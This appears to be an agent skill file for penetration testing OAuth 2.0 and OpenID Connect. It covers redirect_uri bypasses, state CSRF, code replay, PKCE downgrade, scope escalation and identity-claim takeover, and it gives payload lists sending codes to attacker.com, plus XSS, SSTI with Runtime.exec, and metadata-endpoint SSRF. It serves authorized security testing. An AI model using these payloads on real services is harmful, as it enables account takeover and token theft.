---
name: oauth
description: OAuth 2.0 / OpenID Connect attacks — redirect_uri bypass, state/CSRF account-linking, authorization-code theft & replay, token leakage, PKCE downgrade, scope escalation, ID-token/email-claim abuse, and full account takeover chains
---

# OAuth 2.0 / OpenID Connect Attacks

OAuth 2.0 delegates *authorization* (access to resources via tokens); OpenID Connect (OIDC) layers
*identity* on top of it (who the user is, via an `id_token`). When an app offers "Login with
Google/Facebook/GitHub", SSO, or "connect this integration", it is running an OAuth flow — a
multi-step, cross-origin browser dance between four parties: the **Resource Owner** (user), the
**Client** (the app being tested), the **Authorization Server / IdP** (Google, Okta, …), and the
**Resource Server** (the API holding protected data).

The attacker's goal is almost always **account takeover**: steal an authorization code or token,
force the victim to link the attacker's identity to their account, or trick the app into trusting
an identity claim (email/sub) it never verified. Most high-impact OAuth bugs are *logic* flaws in
how the Client validates what comes back — not crypto breaks.

**Core flows and their attack surface:**

| Grant | Flow shape | Where it breaks |
|-------|-----------|-----------------|
| Authorization Code | redirect → `code` → server-side token exchange | `redirect_uri` validation, code theft/replay, `state` bypass |
| Auth Code + PKCE | adds `code_verifier`/`code_challenge` | PKCE not enforced, `plain` downgrade |
| Implicit (deprecated) | redirect → token in URL **fragment** | token exposure via Referer/history/XSS |
| Client Credentials | server-to-server, no user | `client_secret` leakage/brute force |
| Password (ROPC, deprecated) | username+password → token | 2FA bypass |

---

## Attack Surface

Look for OAuth anywhere you see these — each is a place a real bug has lived:

**Discovery & endpoints** — enumerate the implementation first:
- `/.well-known/openid-configuration` and `/.well-known/oauth-authorization-server` (dump every endpoint)
- Authorization endpoint: `/authorize`, `/oauth/authorize`, `/oauth/connect`, `/auth`
- Token endpoint: `/token`, `/oauth/token`
- JWKS: `/jwks`, `/.well-known/jwks.json`
- Userinfo: `/userinfo`, `/me`
- Dynamic client registration: `/register`
- Logout: front-channel logout endpoints (`id_token_hint`, `post_logout_redirect_uri`)

**Authorization-request parameters** (the richest surface — the request that goes *to* the IdP):
- `redirect_uri` — **the single most productive parameter**; any non-exact-match validation is exploitable
- `state` — CSRF protection; missing / static / unvalidated → account-linking CSRF
- `nonce` (OIDC) — replay protection on `id_token`; missing/reused → replay
- `scope` — request higher privileges; also an *injection sink* (XSS/SSTI seen in the wild)
- `response_type` (`code`/`token`/`id_token`) and `response_mode` (`query`/`fragment`/`web_message`)
- `code_challenge` / `code_challenge_method` — PKCE; `plain` vs `S256`
- `prompt` (`none`/`consent`) — `prompt=none` enables *silent* takeover with no user interaction
- `hd` (Google Hosted Domain), `login_hint`, `max_age`, `acr_values`
- `client_id` — client-confusion if IdP mis-binds it to `redirect_uri`

**Token-request / callback parameters:**
- `code`, `grant_type`, `client_secret`, `code_verifier`, `access_token`, `id_token`, `refresh_token`

**ID-token claims the Client must validate** (trusting the wrong one = takeover):
- `sub`, `iss`, `aud`, `exp`/`iat`, and especially **`email` + `email_verified`**

**Client-controlled identity fields** — the classic ATO surface: any callback/`POST` where the
app looks up or creates a user from an **`email`, `username`, or `id` sent by the client** rather
than extracted from the signed token server-side.

**Account linking / integration** — "connect your Google/GitHub/social" features (linking is where
`state`-CSRF becomes takeover), and unlink flows.

**Headers the flow trusts** — `Host` and `Referer` headers used to build the `redirect_uri` or
leak the code/token downstream.

**Registration inputs** (if dynamic registration is open) — `logo_uri`, `jwks_uri`,
`sector_identifier_uri`, `redirect_uris`, `token_endpoint_auth_method` — SSRF and consent-spoofing sinks.

---

## Methodology

**1. Map the implementation.** Pull the discovery documents and identify every endpoint and the
grant type in use:

```bash
curl -s "https://TARGET/.well-known/openid-configuration" | jq .
curl -s "https://TARGET/.well-known/oauth-authorization-server" | jq .
```

**2. Capture a full, legitimate flow** in a proxy (Burp/ZAP) with a test account you control, from
the initial `/authorize` click through the callback and (for code flow) the token exchange. Note
every parameter and where each token/code appears (query, fragment, body, header, `postMessage`).
OAuth is browser-driven — drive the flow end-to-end with a browser and only drop to `curl` for the
token endpoint and for replaying tampered requests.

```
GET /authorize?client_id=APP&response_type=code&redirect_uri=https://app.com/callback
    &scope=openid+email+profile&state=RANDOM&nonce=RANDOM
    &code_challenge=CHALLENGE&code_challenge_method=S256
```

**3. Attack the request going to the IdP** — `redirect_uri`, `state`, `scope`, `prompt`,
`response_mode`, PKCE parameters (see Techniques / Bypass Methods).

**4. Attack the code/token coming back** — code reuse, code-to-client binding, code lifetime, race
redemption, token leakage via Referer/fragment/logs, scope escalation at the token endpoint.

**5. Attack the identity trust** — does the Client verify `email_verified` / `sub` / `aud` / `iss`,
or does it trust a client-supplied email/id? This is where account takeover lives.

**6. Escalate / chain** — a stolen code → token → hit every API endpoint (route to **IDOR**); a
manipulated `id_token` → route to **JWT** attacks (`alg:none`, RS256→HS256 confusion, `jku`/`jwks_uri`
injection); SSRF via registration `logo_uri`/`jwks_uri` → cloud metadata.

---

## Techniques

### Redirect URI manipulation (steal the code/token)
Bypassing `redirect_uri` validation lets the IdP send the victim's code/token to attacker
infrastructure. See **Bypass Methods** for the full payload list. Core idea: if validation isn't an
*exact string match* against the registered allowlist, some variant gets through.

### State parameter / CSRF → forced account linking
The `state` parameter is CSRF protection for the flow. If it's **missing, static, or not validated**:
- Attacker starts a "link social account" flow and captures the callback URL carrying the
  **attacker's** code: `https://app.com/callback?code=ATTACKER_CODE`.
- Victim is made to hit it (`<img src=...>`, link, iframe). With no `state` check, the victim's app
  account gets **linked to the attacker's** identity → attacker logs in via social as the victim.

Test: is `state` present? is it unguessable? does replaying the callback with a *changed* `state`
still succeed? (If yes → not validated.) Also test **Forced Profile Linking**: intercept, drop the
request, replay the captured URL in a second/incognito browser and see if accounts link.

### Authorization code attacks
- **Code reuse** — redeem the same `code` twice at `/token`; the second must fail. If it succeeds, codes are reusable.
- **Code not bound to client** — redeem App A's code with App B's `client_id`/`client_secret`; success = broken audience binding (cross-app code use).
- **Code lifetime** — redeem after 10–15+ min; RFC 6749 says ≤10 min.
- **Brute-force** — hammer `/token` with guessed codes to check for rate limiting.
- **Race / concurrent redemption** — fire many parallel token requests with one code; more than one `access_token` back = race window. (Route to **race-condition** for tooling.)

### Token leakage
- **Implicit fragment** — `#access_token=…` is reachable via XSS on the callback page, browser history, or `postMessage`.
- **Referer leakage** — if the callback page loads any third-party resource (image, script, analytics), the full callback URL (with `code`/`token`) leaks in the `Referer` header. Grep the callback HTML for off-domain `src=`.
- **Token in query string** — some apps put the token in `?access_token=` instead of the fragment → lands in server/proxy logs, history.
- **postMessage interception** — if the callback relays tokens via `postMessage`, an attacker page that opens the flow (e.g. `response_mode=web_message`) can register a `message` listener and exfiltrate.

### `response_mode` downgrade
Default `response_mode=query`. Switching to `fragment` (or vice-versa depending on flow) can move a
`code` into the URL fragment / into logs where it wasn't expected — leaking it. Always test flipping it.

### `prompt=none` — silent takeover
Replace `prompt=consent` with `prompt=none`. If the server silently redirects and issues a code/token
with **no consent UI**, the whole attack chain works by merely making the victim visit a link — no
interaction needed. Test it on every flow you find.

### Scope attacks
- **Scope escalation at token endpoint** — code was granted `scope=read`; request `scope=read+write+admin` at `/token`. If the token comes back with the wider scope → escalation.
- **Scope escalation on refresh** — `grant_type=refresh_token&scope=read+write+admin`.
- **Remove `email` from scope** — if the app can't read `userinfo.email` (scope omitted) it can't verify domain/identity, opening `hd`/email-trust bypasses.

### ROPC — 2FA bypass
`grant_type=password&username=…&password=…`. If a token comes back, the browser-based 2FA is bypassed
entirely — file as a standalone auth-bypass finding.

### OIDC identity-claim abuse (highest-impact ATO)
- **Client-supplied email trust** — if the app finds/creates the user from an `email` sent as a *client parameter* (not extracted from the signed token), tamper it: set the victim's email, or send `undefined`/`null`/`[]` and watch the lookup. (Facebook/Google misconfig class.)
- **`email_verified` ignored** — attacker registers at the IdP with the victim's (unverified) email → logs into target → app trusts `email`, links/creates the victim's account.
- **Microsoft nOAuth** — multi-tenant apps that key accounts on **`email` instead of the immutable `sub`/`oid`**: attacker sets an arbitrary email on their own tenant → cross-account takeover. Verify the app links on `sub`/`oid`, not `email`.
- **Access-token / `app_id` confusion** — server accepts *any* provider access token without checking it was issued for *this* `client_id`/`app_id`. Attacker makes their own OAuth app, gets the victim's token through it, and replays it at the target's "login with Facebook" → ATO. (HackerOne #101977, #314808.)
- **ID token vs access token** — APIs must reject `id_token`s; verify `token_type`/`aud`.
- **Nonce bypass** — omit or reuse `nonce`; if accepted, `id_token` replay is possible.

### Google `hd` (Hosted Domain) bypass
Apps restricting signup to a corporate domain via `hd=company.com`: **change it to `hd=gmail.com` or
remove it**, then finish auth with a personal Gmail. If the backend doesn't re-verify the domain
inside the returned `id_token`, a personal account is accepted.

### Host header injection → token theft
App builds the `redirect_uri` from the incoming `Host` header. Set `Host: attacker.com`; the IdP is
told to return `oauth_token`/`verifier` to the attacker's server. Send the link to a logged-in
victim → their tokens land on the attacker. (HackerOne #317476 — Twitter-style flow.)

### IDOR in OAuth `id=`
In a connect/link `POST` that carries `id=` alongside `access_token`, change `id` to another
account's id to bind/takeover it:
```
POST /oauth/Connect
firstname=I&lastname=am&image=URL&anti_csrf=CSRF&id=VICTIM_ID&access_token=***
```

### JSON/XML extension on the OAuth endpoint
Append `.json`/`.xml` to the connect endpoint — some frameworks then serialize the token into the
response body: `POST /oauth/Connect.json`. (HackerOne #850022.)

### Injection into OAuth parameters
- **XSS** in `/connect`/callback — reflected params (`state`, `redirect_uri`, `scope`, `client_id`); try `<script>alert(1)</script>`, error-triggering junk to surface reflections, and DOM sinks in `next_url`/`redirect_uri` (`javascript:`, `data:` schemes). (HackerOne #311639.)
- **SSTI in `scope`** — probe `${1338-1}`; if it renders `1337`, escalate (`${T(java.lang.Runtime).getRuntime().exec(...)}`), URL-encode `{`/`}` as `%7b`/`%7d`. (CVE-2018-1260 class.)

### Registration-based SSRF & consent spoofing
If `/register` is open: point `logo_uri`/`jwks_uri`/`sector_identifier_uri` at
`http://169.254.169.254/…` or internal hosts — if the IdP fetches them, that's SSRF (cloud metadata).
Register a client with a real company's `logo_uri`/`client_name` for **consent-screen spoofing**.

### Pre-account-takeover
Register traditionally with an email you own (leave it **unverified**), log out, then sign in via
OAuth with the *same* email. If the two accounts merge and your original password still logs into the
merged account, you have a persistent backdoor. Also: register at the target via a phone-only social
account, then add the victim's email in settings.

### `client_secret` exposure & brute force
- Hunt for `client_secret` in JS bundles, mobile binaries, git history — leaked secret = mint tokens.
- Test `/token` for **no rate limiting/lockout** on `client_secret` guesses; check secret length/entropy; try `grant_type=client_credentials` directly if the secret looks weak/predictable.

### Chaining to full ATO / lateral movement
- **Open redirect → code theft** — IdP validates `app.com`, the app's own open redirect (`/go?url=`) relays the `code`/Referer to the attacker.
- **XSS → token theft** — steal tokens from `localStorage`; refresh token → persistent access.
- **Token exchange (RFC 8693) → service impersonation**; **scope elevation → privilege escalation**; **IdP confusion → cross-tenant** (redeem Tenant A's code at Tenant B's token endpoint under weak `iss` validation).
- **JWT algorithm confusion** on the `id_token` (RS256→HS256, `alg:none`) → forge tokens. Route to **auth-jwt**.

---

## Bypass Methods

### redirect_uri validation bypasses
Try these against `redirect_uri` (and `post_logout_redirect_uri`) in order; the first that the IdP
accepts while landing on your host wins:

```
# Arbitrary / lookalike domains
redirect_uri=https://attacker.com/callback
redirect_uri=https://app.com.attacker.com/callback     # suffix confusion
redirect_uri=https://attacker.com/app.com/callback
redirect_uri=https://app.com.evil.com                  # weak regex

# Subdomain / localhost
redirect_uri=https://attacker.app.com/callback
redirect_uri=https://localhost.attacker.com/callback

# Path traversal (defeats directory-level checks)
redirect_uri=https://app.com/callback/../attacker-page
redirect_uri=https://app.com/callback/..%2f..%2fattacker
redirect_uri=https://app.com/path/../../../evilsite.com

# Open-redirect chaining (IdP sees app.com; app bounces to attacker with code)
redirect_uri=https://app.com/redirect?url=https://attacker.com
redirect_uri=https://app.com/callback?next=https://attacker.com

# Parameter pollution (duplicate redirect_uri)
...&redirect_uri=https://app.com/callback&redirect_uri=https://attacker.com

# Userinfo / special-char confusion
redirect_uri=https://app.com@attacker.com/callback
redirect_uri=https://attacker.com\@app.com
redirect_uri=https://attacker.com?@app.com
redirect_uri=https://app.com%00.attacker.com           # null byte
redirect_uri=https://app.com%23.attacker.com           # fragment (#)
redirect_uri=//attacker.com/callback                   # protocol-relative
redirect_uri=app.com%0d%0aattacker.com                 # CRLF

# Scope-driven relaxation (some IdPs loosen validation on odd scopes)
...&scope=invalid&redirect_uri=https://attacker.com
```

### state / CSRF bypass
- Remove `state` entirely (`&state=` or omit) — accepted callback = CSRF possible.
- Replay a captured callback with a **modified** `state` value — if accepted, `state` isn't validated.
- Static/predictable `state` — treat as no protection.

### PKCE bypass
- **Not enforced** — redeem the `code` at `/token` **without** `code_verifier`. If a token comes back, stolen codes are usable without the challenge.
- **`plain` downgrade** — send `code_challenge_method=plain`; then `code_verifier` == `code_challenge`, so anyone who observes the challenge can redeem. If `S256` isn't forced, this works.

### Redirect-scheme / filter bypass for XSS in redirect
When the redirect value is reflected/followed and `https://` is whitelisted, try alternate schemes:
`javascript://`, `jaVAscript://` (case), `data:` (highest value —
`data:text/html;charset=UTF-8,<script>alert(1)</script>`), `ftp://`. Test in **Firefox** too, and
drop `state` if you need to force a fresh login. For WAF'd `alert()`, use
`prompt(document.domain)` or `<marquee onfinish=...>`.

### Interaction-minimizing bypass
Add `prompt=none` to any attack URL so the flow completes **silently** — turns a "victim must click
through consent" bug into a "victim merely visits a link" bug.

---

## Validation

Confirm a real, reportable issue and rule out false positives before escalating:

- **redirect_uri "bypass" that only shows an error page** is not a finding — you must land on your
  host **with the `code`/`token` actually delivered**. Verify the credential arrives on
  attacker-controlled infrastructure (check your listener/logs), not just that the redirect happened.
- **Reproduce cross-account.** Account-takeover claims (email trust, nOAuth, forced linking, `id=`
  IDOR) must be demonstrated with **two accounts you control** — attacker links/logs into the
  victim's account, not merely "the request returned 200".
- **Code reuse / lifetime / no-PKCE** — confirm the token endpoint actually **returns a valid
  `access_token`** on the abusive request, and that the token works against a protected resource. A
  rejected second redemption is *correct* behavior, not a bug.
- **`state` present but random ≠ vulnerable.** Only call it broken if replaying with a *changed/empty*
  `state` is accepted. Properly enforced exact `redirect_uri` + validated `state` + enforced `S256`
  PKCE are the *correct* defenses — pivot to token leakage / identity-claim trust instead of forcing
  a non-finding.
- **`email_verified` / claim trust** — prove the app trusts the unverified/tampered claim by
  actually gaining access, and confirm whether the *IdP* or the *Client* is the party at fault
  (report against the Client that fails to validate).
- **Injection (XSS/SSTI)** — require code execution / expression evaluation reflected back
  (`${1338-1}`→`1337`, `alert()` firing), not just a reflected string.
- **Silent flows** — for `prompt=none` findings, confirm the token/code is issued with the consent
  UI genuinely skipped for a session that shouldn't have standing consent.

When routing onward, pass: the OAuth flow type, the IdP, the exact working bypass, and any
tokens/codes obtained (→ **idor** for the API, **auth-jwt** for `id_token` manipulation,
**ssrf** for registration-endpoint fetches, **race-condition** for concurrent code redemption).

## References

- SnailSploit offensive-checklist — OAuth: https://github.com/SnailSploit/offensive-checklist/blob/main/oauth.md
- PortSwigger Web Security Academy — OAuth authentication labs
- OWASP Cheat Sheet — OAuth 2.0 / OIDC
- RFC 6749 (OAuth 2.0), RFC 6819 (threat model), RFC 8252 (native apps), RFC 8693 (token exchange), RFC 9449 (DPoP); OAuth 2.1 draft; FAPI 1.0/2.0
- Real-world reports: HackerOne #101977, #314808, #317476, #202781, #311639, #850022; nOAuth (Microsoft); Airbnb OAuth token theft (arneswinnen.net); TikTok ATO (lauritz-holtmann)
